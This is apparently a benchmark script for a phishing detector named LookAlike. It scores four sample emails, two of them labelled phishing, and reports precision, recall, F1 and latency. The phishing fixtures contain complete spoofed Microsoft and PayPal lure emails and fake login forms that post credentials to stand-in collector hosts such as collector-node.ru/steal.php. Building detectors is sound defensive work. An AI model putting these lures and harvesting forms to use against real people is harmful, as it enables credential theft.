"""Evaluation & ablation benchmark script for LookAlike (Synopsis Section 11.2)."""
from __future__ import annotations

import asyncio
import json
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from app.core.config import get_settings
from app.db.database import get_session_factory, init_db
from app.services.pipeline import run_investigation_pipeline


SAMPLES = [
    {
        "label": 1,
        "name": "Microsoft 365 Billing Spoof + Exfil Form",
        "raw_eml": (
            b'From: "Microsoft Billing" <billing@secure-update365.net>\r\n'
            b"Reply-To: support@collector-node.ru\r\n"
            b"Subject: URGENT: Immediate account suspension within 24 hours\r\n"
            b"Authentication-Results: mx.example.org; spf=fail; dkim=fail; dmarc=fail\r\n"
            b"Content-Type: text/html; charset=utf-8\r\n\r\n"
            b'<p>Immediate account suspension within 24h. Verify your password immediately.</p>'
            b'<a href="http://login-microsoft-portal.xyz/auth.php">https://office.com/login</a>'
        ),
        "target_url": "http://login-microsoft-portal.xyz/auth.php",
        "html_content": (
            "<html><head><title>Microsoft 365 Sign in</title></head><body>"
            '<form action="http://collector-node.ru/steal.php" method="POST">'
            '<input type="email" name="email"/><input type="password" name="passwd"/>'
            "<button type='submit'>Sign in</button></form></body></html>"
        ),
    },
    {
        "label": 1,
        "name": "PayPal Typosquat Verification Lure",
        "raw_eml": (
            b'From: "PayPal Security" <alert@paypa1-verify.xyz>\r\n'
            b"Subject: Final warning: unauthorized login detected\r\n"
            b"Content-Type: text/plain; charset=utf-8\r\n\r\n"
            b"Failure to verify your credentials within 12 hours will result in permanent suspension. "
            b"Confirm your password at https://paypa1-verify.xyz/signin"
        ),
        "target_url": "https://paypa1-verify.xyz/signin",
        "html_content": (
            "<html><head><title>PayPal Login</title></head><body>"
            '<form action="https://harvest-drop.top/collect" method="POST">'
            '<input type="text" name="username"/><input type="password" name="password"/>'
            "<button>Log In</button></form></body></html>"
        ),
    },
    {
        "label": 0,
        "name": "Legitimate GitHub Release Notification",
        "raw_eml": (
            b'From: "GitHub" <noreply@github.com>\r\n'
            b"Subject: [LookAlike] Release v1.1.0 published\r\n"
            b"Authentication-Results: mx.example.org; spf=pass; dkim=pass; dmarc=pass\r\n"
            b"Content-Type: text/html; charset=utf-8\r\n\r\n"
            b'<p>Release notes are available on GitHub.</p>'
            b'<a href="https://github.com/serene-ks/LookAlike">https://github.com/serene-ks/LookAlike</a>'
        ),
        "target_url": "https://github.com/serene-ks/LookAlike",
        "html_content": "<html><head><title>GitHub Release</title></head><body><h1>v1.1.0</h1></body></html>",
    },
    {
        "label": 0,
        "name": "Benign Internal Newsletter",
        "raw_eml": (
            b'From: "GLAU Events" <events@gla.ac.in>\r\n'
            b"Subject: Weekly AI/ML Seminar Schedule\r\n"
            b"Authentication-Results: mx.gla.ac.in; spf=pass; dkim=pass; dmarc=pass\r\n"
            b"Content-Type: text/plain; charset=utf-8\r\n\r\n"
            b"Join us on Friday at 3 PM for the seminar on multimodal AI."
        ),
        "target_url": None,
        "html_content": None,
    },
]


async def main() -> None:
    get_settings()
    await init_db()
    factory = get_session_factory()

    tp = fp = tn = fn = 0
    latencies: list[float] = []
    details = []

    async with factory() as session:
        for sample in SAMPLES:
            report = await run_investigation_pipeline(
                db=session,
                raw_eml_bytes=sample["raw_eml"],
                target_url=sample["target_url"],
                html_content=sample["html_content"],
                enable_live_dns=False,
                enable_web_sandbox=False,
                enable_slm=False,
            )
            pred = 1 if report.threat_fusion.threat_score >= 45 else 0
            y = sample["label"]
            if pred == 1 and y == 1:
                tp += 1
            elif pred == 1 and y == 0:
                fp += 1
            elif pred == 0 and y == 0:
                tn += 1
            else:
                fn += 1
            latencies.append(report.total_latency_ms)
            details.append(
                {
                    "name": sample["name"],
                    "expected_phishing": bool(y),
                    "score": report.threat_fusion.threat_score,
                    "severity": report.threat_fusion.severity.value,
                    "latency_ms": report.total_latency_ms,
                }
            )

    precision = tp / max(tp + fp, 1)
    recall = tp / max(tp + fn, 1)
    f1 = (2 * precision * recall) / max(precision + recall, 1e-9)
    print(
        json.dumps(
            {
                "dataset_size": len(SAMPLES),
                "tp": tp,
                "fp": fp,
                "tn": tn,
                "fn": fn,
                "precision": round(precision, 4),
                "recall": round(recall, 4),
                "f1_score": round(f1, 4),
                "avg_latency_ms": round(sum(latencies) / len(latencies), 2),
                "max_latency_ms": round(max(latencies), 2),
                "samples": details,
            },
            indent=2,
        )
    )


if __name__ == "__main__":
    asyncio.run(main())
